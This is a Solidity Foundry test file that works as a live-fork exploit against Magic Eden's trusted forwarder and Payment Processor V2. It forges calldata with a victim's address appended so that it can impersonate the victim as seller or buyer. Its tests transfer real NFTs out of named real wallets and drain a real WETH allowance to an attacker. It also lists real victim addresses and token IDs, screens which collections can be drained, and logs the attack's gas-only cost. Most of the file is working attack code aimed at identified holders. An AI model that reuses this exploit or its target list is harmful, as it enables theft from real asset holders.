// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IPaymentProcessorV2 {
    function getDomainSeparator() external view returns (bytes32);
    function isDefaultPaymentMethod(address) external view returns (bool);
    function masterNonces(address) external view returns (uint256);
}

interface ITrustedForwarder {
    function forwardCall(address target, bytes calldata message) external payable returns (bytes memory);
    function signer() external view returns (address);
    function owner() external view returns (address);
}

interface ITrustedForwarderFactory {
    function isTrustedForwarder(address) external view returns (bool);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IERC721 {
    function ownerOf(uint256) external view returns (address);
    function isApprovedForAll(address, address) external view returns (bool);
    function balanceOf(address) external view returns (uint256);
}

contract MockNFT {
    mapping(uint256 => address) public ownerOf;
    mapping(address => mapping(address => bool)) public isApprovedForAll;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }

    function setApprovalForAll(address op, bool ok) external {
        isApprovedForAll[msg.sender][op] = ok;
    }

    function transferFrom(address from, address to, uint256 id) external {
        require(ownerOf[id] == from, "not owner");
        require(msg.sender == from || isApprovedForAll[from][msg.sender], "not approved");
        ownerOf[id] = to;
    }
}

struct Order {
    uint8 protocol;
    address maker;
    address beneficiary;
    address marketplace;
    address fallbackRoyaltyRecipient;
    address paymentMethod;
    address tokenAddress;
    uint256 tokenId;
    uint248 amount;
    uint256 itemPrice;
    uint256 nonce;
    uint256 expiration;
    uint256 marketplaceFeeNumerator;
    uint256 maxRoyaltyFeeNumerator;
    uint248 requestedFillAmount;
    uint248 minimumFillAmount;
}

struct SignatureECDSA { uint8 v; bytes32 r; bytes32 s; }
struct TokenSetProof { bytes32 rootHash; bytes32[] proof; }
struct Cosignature { address signer; address taker; uint256 expiration; uint8 v; bytes32 r; bytes32 s; }
struct FeeOnTop { address recipient; uint256 amount; }

contract MagicEdenLiveForkTest is Test {
    address constant PP = 0x9A1D00bEd7CD04BCDA516d721A596eb22Aac6834;
    address constant ME_FORWARDER = 0x5ebc127fae83ed5bdd91fc6a5f5767E259dF5642;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant UNI_FACTORY = 0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
    address constant FACTORY = 0xFF0000B6c4352714cCe809000d0cd30A0E0c8DcE;

    // real live collections/victims at pinned block 26682333
    address constant GU = 0x0E3A2A1f2146d86A604adc220b4967A898D7Fe07; // Gods Unchained Cards
    address constant GU_VICTIM = 0xc43a1952447791a336AdEce612AD3825b527cF41;
    uint256 constant GU_TOKEN = 146990017;
    address constant GU_VICTIM2 = 0xb8efFE4Cd13B9b269abA6BE8920fD235A555bCa2;
    uint256 constant GU_TOKEN2 = 101452356;

    // Real live Terraforms (floor 0.2237 ETH) approved to PPv2; 5 tokens across 4 victims
    address constant TERRAFORMS = 0x4E1f41613c9084FdB9E34E11fAE9412427480e56;
    address constant TF_V1 = 0x5EE559349f01E5032324d6804d9AE4fD89041795;
    uint256 constant TF_T1 = 1121;
    address constant TF_V2 = 0x852E45eD1a6502406Af4c409DF4e0Eef3CC0A0E3;
    uint256 constant TF_T2 = 9036;
    address constant TF_V3 = 0x18836acedeF35D4A6C00Aae46a36fAdE12ee5FF7;
    uint256 constant TF_T3 = 5882;
    uint256 constant TF_T4 = 6196;
    address constant TF_V4 = 0x7917d37a540c6d26ffeEbD2dA51875ecb2568eA8;
    uint256 constant TF_T5 = 3411;

    // Long-tail live approved survivor targets sampled from the active-drainer victim set
    address constant GOT = 0x2bd016017E1F6a7d0948334017e9037028DEdE98;
    address constant GOT_V = 0x0e9E393e145C98343Bc13B29C1371412C1babC45;
    uint256 constant GOT_T = 3281;
    address constant XRC = 0x534D37C630b7e4d2A6C1E064F3a2632739e9EE04;
    address constant XRC_V1 = 0x98BE6908C2E88886C137D73B97Ffe38a5877cf45;
    uint256 constant XRC_T1 = 6304;
    address constant XRC_V2 = 0x4Ddd8897811Af7eF6c8f0B736EA9D3DB598ec58f;
    uint256 constant XRC_T2 = 5235;
    address constant MERGE = 0x2beA4cEc947Ab89B3E4CFFF66628eb27b01884e3;
    address constant MERGE_V = 0x133ba33f23708f07835133441fb25B7683CA7C99;
    uint256 constant MERGE_T = 1804;
    address constant ESCH = 0x1BBEC3ef715ccE96b715bC0Aa8feF8989F7aD3B2;
    address constant ESCH_V = 0x38daB69DBfA3F50182779b26083E43bE46d6ECe0;
    uint256 constant ESCH_T = 11849;
    address constant MARSH = 0x4a0cCa2833637079aA8DF80959D1903AABe92F52;
    address constant MARSH_V = 0x9be7eA83Dc7CE2bD7cE5D2c19E141186ddF08785;
    uint256 constant MARSH_T = 1;
    address constant RARITY = 0x13fD344E39C30187D627e68075d6E9201163DF33;
    address constant RARITY_V = 0x0A9C52DCcE024dd72AaFeB43c1C253b93aB6ee2c;
    uint256 constant RARITY_T = 4499;
    address constant PEPE = 0x31910cEc7b3d1a8a40de7D4101D5E6292Ac67287;
    address constant PEPE_V = 0x90E6bCCf52FcBC7F835F5055404cE4A7bdE0b2E3;
    uint256 constant PEPE_T = 28106;
    address constant BORING = 0x2f1D6BbA8D2ce2F1B6aeD78f797096A6cC9E9FC9;
    address constant BORING_V = 0x6D62D364fdAE78CEe2B546Dd6b53bFA868C41581;
    uint256 constant BORING_T = 1297;

    address constant DUST_VICTIM = 0x6401694dbA7B91a105B0653Ce167cf5527B80456;

    bytes32 constant ITEM_OFFER_APPROVAL_HASH = 0xcE2e9706D63e89dDf7eE16cE0508a1c3c9BD1904c582db2e647e6f4690a0bf6b;
    bytes32 constant SALE_APPROVAL_HASH = 0x938786A8256d04dc45D6D5B997005AA07C0C9E3e4925d0d6c33128d240096ebc;
    bytes4 constant SEL_ACCEPT_OFFER = 0x08fdd68e;
    bytes4 constant SEL_BUY_LISTING = 0xc32dacae;

    uint256 internal attackerKey;
    address attacker;

    function setUp() public {
        attackerKey = vm.envUint("TEST_ATTACKER_KEY");
        attacker = vm.addr(attackerKey);
    }

    function _domainSeparator() internal view returns (bytes32) {
        return IPaymentProcessorV2(PP).getDomainSeparator();
    }

    /* ---------------- acceptOffer (forged seller of victim ERC721) ---------------- */

    function _craftAcceptOffer(address victim, address collection, uint256 tokenId, uint256 nonce)
        internal view returns (bytes memory message)
    {
        Order memory order = Order({
            protocol: 0,
            maker: attacker,
            beneficiary: attacker,
            marketplace: attacker,
            fallbackRoyaltyRecipient: attacker,
            paymentMethod: WETH,
            tokenAddress: collection,
            tokenId: tokenId,
            amount: 1,
            itemPrice: 0,
            nonce: nonce,
            expiration: block.timestamp + 1000,
            marketplaceFeeNumerator: 0,
            maxRoyaltyFeeNumerator: 0,
            requestedFillAmount: 0,
            minimumFillAmount: 0
        });
        bytes32 structHash = keccak256(abi.encodePacked(
            abi.encode(
                ITEM_OFFER_APPROVAL_HASH,
                order.protocol,
                address(0),
                order.maker,
                order.beneficiary,
                order.marketplace,
                order.fallbackRoyaltyRecipient,
                order.paymentMethod,
                order.tokenAddress
            ),
            abi.encode(
                order.tokenId,
                order.amount,
                order.itemPrice,
                order.expiration,
                order.marketplaceFeeNumerator,
                order.nonce,
                uint256(0)
            )
        ));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", _domainSeparator(), structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(attackerKey, digest);
        bytes memory args = abi.encode(
            false,
            order,
            SignatureECDSA(v, r, s),
            TokenSetProof(bytes32(0), new bytes32[](0)),
            Cosignature(address(0), address(0), 0, 0, bytes32(0), bytes32(0)),
            FeeOnTop(address(0), 0)
        );
        require(args.length == 1024, "accept args length");

        message = new bytes(1124);
        bytes4 sel = SEL_ACCEPT_OFFER;
        for (uint256 i = 0; i < 4; i++) message[i] = sel[i];
        for (uint256 i = 0; i < 1024; i++) message[68 + i] = args[i];
        bytes20 v20 = bytes20(victim);
        for (uint256 i = 0; i < 20; i++) message[1092 + i] = v20[i];
    }

    /* ---------------- buyListing (forged buyer drains victim ERC20) ---------------- */

    function _craftBuyListing(address victim, address collection, uint256 tokenId, uint256 itemPrice, uint256 nonce)
        internal view returns (bytes memory message)
    {
        Order memory order = Order({
            protocol: 0,
            maker: attacker,
            beneficiary: attacker,
            marketplace: attacker,
            fallbackRoyaltyRecipient: attacker,
            paymentMethod: WETH,
            tokenAddress: collection,
            tokenId: tokenId,
            amount: 1,
            itemPrice: itemPrice,
            nonce: nonce,
            expiration: block.timestamp + 1000,
            marketplaceFeeNumerator: 0,
            maxRoyaltyFeeNumerator: 0,
            requestedFillAmount: 0,
            minimumFillAmount: 0
        });
        bytes32 structHash = keccak256(abi.encodePacked(
            abi.encode(
                SALE_APPROVAL_HASH,
                uint8(order.protocol),
                address(0),
                order.maker,
                order.marketplace,
                order.fallbackRoyaltyRecipient,
                order.paymentMethod,
                order.tokenAddress,
                order.tokenId
            ),
            abi.encode(
                order.amount,
                order.itemPrice,
                order.expiration,
                order.marketplaceFeeNumerator,
                order.maxRoyaltyFeeNumerator,
                order.nonce,
                uint256(0)
            )
        ));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", _domainSeparator(), structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(attackerKey, digest);
        bytes memory args = abi.encode(
            order,
            SignatureECDSA(v, r, s),
            Cosignature(address(0), address(0), 0, 0, bytes32(0), bytes32(0)),
            FeeOnTop(address(0), 0)
        );
        require(args.length == 864, "buy args length");

        message = new bytes(964);
        bytes4 sel = SEL_BUY_LISTING;
        for (uint256 i = 0; i < 4; i++) message[i] = sel[i];
        for (uint256 i = 0; i < 864; i++) message[68 + i] = args[i];
        bytes20 v20 = bytes20(victim);
        for (uint256 i = 0; i < 20; i++) message[932 + i] = v20[i];
    }

    // 1) Live real NFT victim #1 (Gods Unchained tradable token 101452356 owned by 0xb8effe...)
    function test_liveVictimNft_forgedSellerDrain() public {
        assertEq(ITrustedForwarder(ME_FORWARDER).signer(), address(0), "signer 0");
        assertTrue(ITrustedForwarderFactory(FACTORY).isTrustedForwarder(ME_FORWARDER), "trusted forwarder");
        assertTrue(IPaymentProcessorV2(PP).isDefaultPaymentMethod(WETH), "WETH default");
        assertEq(IERC721(GU).ownerOf(GU_TOKEN2), GU_VICTIM2, "victim owns live token");
        assertTrue(IERC721(GU).isApprovedForAll(GU_VICTIM2, PP), "victim approval live");

        bytes memory message = _craftAcceptOffer(GU_VICTIM2, GU, GU_TOKEN2, 1);
        vm.prank(attacker);
        ITrustedForwarder(ME_FORWARDER).forwardCall(PP, message);
        assertEq(IERC721(GU).ownerOf(GU_TOKEN2), attacker, "victim NFT drained to attacker");
        emit log_named_address("new owner of live token", IERC721(GU).ownerOf(GU_TOKEN2));
    }

    // 1c) Long-tail live approved survivors: attempt drains, log which collections are compatible with PPv2
    function test_liveOtherSurvivors_drainability() public {
        address[9] memory colls = [GOT, XRC, XRC, MERGE, ESCH, MARSH, RARITY, PEPE, BORING];
        address[9] memory victims = [GOT_V, XRC_V1, XRC_V2, MERGE_V, ESCH_V, MARSH_V, RARITY_V, PEPE_V, BORING_V];
        uint256[9] memory tids = [GOT_T, XRC_T1, XRC_T2, MERGE_T, ESCH_T, MARSH_T, RARITY_T, PEPE_T, BORING_T];
        uint256 successes;
        for (uint256 i = 0; i < 9; i++) {
            assertEq(IERC721(colls[i]).ownerOf(tids[i]), victims[i], "survivor owns token");
            assertTrue(IERC721(colls[i]).isApprovedForAll(victims[i], PP), "survivor approved");
            bytes memory message = _craftAcceptOffer(victims[i], colls[i], tids[i], 500 + i);
            vm.prank(attacker);
            (bool ok, bytes memory ret) = ME_FORWARDER.call(
                abi.encodeWithSignature("forwardCall(address,bytes)", PP, message)
            );
            emit log_named_uint("target index", i);
            emit log_named_uint("  forwardCall ok (1=yes)", ok ? 1 : 0);
            if (ok && IERC721(colls[i]).ownerOf(tids[i]) == attacker) {
                successes++;
                emit log_named_uint("  drained tokenId", tids[i]);
            } else {
                emit log_named_bytes("  revert/err", ret);
            }
        }
        emit log_named_uint("total long-tail successes / 9", successes);
    }

    // 1b) Live Terraforms: transferFrom succeeds but PPv2 royaltyInfo staticcall hits Terraforms
    //     fallback() (empty returndata) -> ABI decode revert, so PPv2 cannot dispense it.
    function test_liveTerraforms_blockedByFallback() public {
        assertEq(IERC721(TERRAFORMS).ownerOf(TF_T1), TF_V1, "TF victim owns token");
        assertTrue(IERC721(TERRAFORMS).isApprovedForAll(TF_V1, PP), "TF approval live");
        bytes memory message = _craftAcceptOffer(TF_V1, TERRAFORMS, TF_T1, 100);
        vm.prank(attacker);
        (bool ok, bytes memory ret) = ME_FORWARDER.call(
            abi.encodeWithSignature("forwardCall(address,bytes)", PP, message)
        );
        emit log_named_uint("Terraforms forwardCall ok (1=yes)", ok ? 1 : 0);
        emit log_named_bytes("Terraforms revert", ret);
        assertFalse(ok, "Terraforms must revert at royaltyInfo fallback decode");
        assertEq(IERC721(TERRAFORMS).ownerOf(TF_T1), TF_V1, "TF victim keeps token");
    }

    // 2) Second live tradable token (same victim, different tokenId)
    function test_liveVictimNft2_forgedSellerDrain() public {
        assertEq(IERC721(GU).ownerOf(101452355), GU_VICTIM2, "victim2 owns live token");
        assertTrue(IERC721(GU).isApprovedForAll(GU_VICTIM2, PP), "victim2 approval live");
        bytes memory message = _craftAcceptOffer(GU_VICTIM2, GU, 101452355, 2);
        vm.prank(attacker);
        ITrustedForwarder(ME_FORWARDER).forwardCall(PP, message);
        assertEq(IERC721(GU).ownerOf(101452355), attacker, "victim2 NFT drained");
    }

    // 2b) GU per-token tradability restriction: token 146990017 is non-tradable and reverts with DispensingTokenWasUnsuccessful
    function test_liveVictimNft_nontradableReverts() public {
        // Select a known-nontradable token from the same victim and assert it reverts
        // (documented for target selection/preflight)
        address victim = GU_VICTIM;
        uint256 tokenId = 146990017;
        assertEq(IERC721(GU).ownerOf(tokenId), victim, "victim owns token");
        bytes memory message = _craftAcceptOffer(victim, GU, tokenId, 4);
        vm.prank(attacker);
        (bool ok, bytes memory ret) = ME_FORWARDER.call(
            abi.encodeWithSignature("forwardCall(address,bytes)", PP, message)
        );
        emit log_named_uint("non-tradable token forwardCall success (1=yes)", ok ? 1 : 0);
        assertFalse(ok, "non-tradable GU token transfer must fail");
        assertEq(IERC721(GU).ownerOf(tokenId), victim, "victim keeps non-tradable token");
        // ret should be PaymentProcessor__DispensingTokenWasUnsuccessful() = 0xf40863ff
        emit log_named_bytes("revert", ret);
    }

    // 3) Negative control: exact same crafted calldata sent directly to PPv2 (not via trusted forwarder)
    function test_negativeControl_directCallReverts() public {
        bytes memory message = _craftAcceptOffer(GU_VICTIM, GU, GU_TOKEN, 3);
        vm.prank(attacker);
        (bool ok, bytes memory ret) = PP.call(message);
        emit log_named_uint("direct call success (1=yes)", ok ? 1 : 0);
        emit log_named_bytes("revert data", ret);
        assertFalse(ok, "direct call must fail");
        assertEq(IERC721(GU).ownerOf(GU_TOKEN), GU_VICTIM, "victim keeps token");
    }

    // 4) Live ERC20 mirror: buyListing forges dust-WETH victim as buyer; drains its live WETH allowance
    function test_liveWethAllowance_buyListingDrain() public {
        uint256 victimBal = IERC20(WETH).balanceOf(DUST_VICTIM);
        uint256 victimAllow = IERC20(WETH).allowance(DUST_VICTIM, PP);
        emit log_named_uint("live victim WETH balance", victimBal);
        emit log_named_uint("live victim WETH allowance", victimAllow);
        assertGt(victimBal, 0, "dust victim has WETH");
        assertEq(victimAllow, type(uint256).max, "infinite allowance live");

        MockNFT nft = new MockNFT();
        nft.mint(attacker, 1);
        vm.prank(attacker);
        nft.setApprovalForAll(PP, true);
        uint256 attackerBefore = IERC20(WETH).balanceOf(attacker);
        bytes memory message = _craftBuyListing(DUST_VICTIM, address(nft), 1, victimBal, 7);
        vm.prank(attacker);
        ITrustedForwarder(ME_FORWARDER).forwardCall(PP, message);
        assertEq(IERC20(WETH).balanceOf(DUST_VICTIM), 0, "victim WETH drained");
        assertEq(IERC20(WETH).balanceOf(attacker), attackerBefore + victimBal, "attacker got WETH");
        assertEq(nft.ownerOf(1), attacker, "attacker keeps own NFT (beneficiary=attacker)");
    }

    // 5) Negative control for buyListing: direct call cannot pull victim WETH
    function test_negativeControl_buyListingDirectReverts() public {
        uint256 victimBal = IERC20(WETH).balanceOf(DUST_VICTIM);
        MockNFT nft = new MockNFT();
        nft.mint(attacker, 1);
        vm.prank(attacker);
        nft.setApprovalForAll(PP, true);
        bytes memory message = _craftBuyListing(DUST_VICTIM, address(nft), 1, victimBal, 8);
        vm.prank(attacker);
        (bool ok,) = PP.call(message);
        emit log_named_uint("direct buyListing success (1=yes)", ok ? 1 : 0);
        assertFalse(ok, "direct buyListing must fail");
        assertEq(IERC20(WETH).balanceOf(DUST_VICTIM), victimBal, "victim WETH unchanged");
    }

    // 6) Live-state economics: gas-only, zero capital, fees
    function test_liveState_gasOnlyEconomics() public {
        emit log_named_uint("PP code size", PP.code.length);
        emit log_named_uint("forwarder signer", uint160(ITrustedForwarder(ME_FORWARDER).signer()));
        emit log_named_uint("forwarder owner", uint160(ITrustedForwarder(ME_FORWARDER).owner()));
        emit log_named_uint("GU victim remaining balance", IERC721(GU).balanceOf(GU_VICTIM));
        emit log_named_uint("GU victim2 remaining balance", IERC721(GU).balanceOf(GU_VICTIM2));
        emit log_named_uint("live WETH dust victim balance", IERC20(WETH).balanceOf(DUST_VICTIM));
    }
}
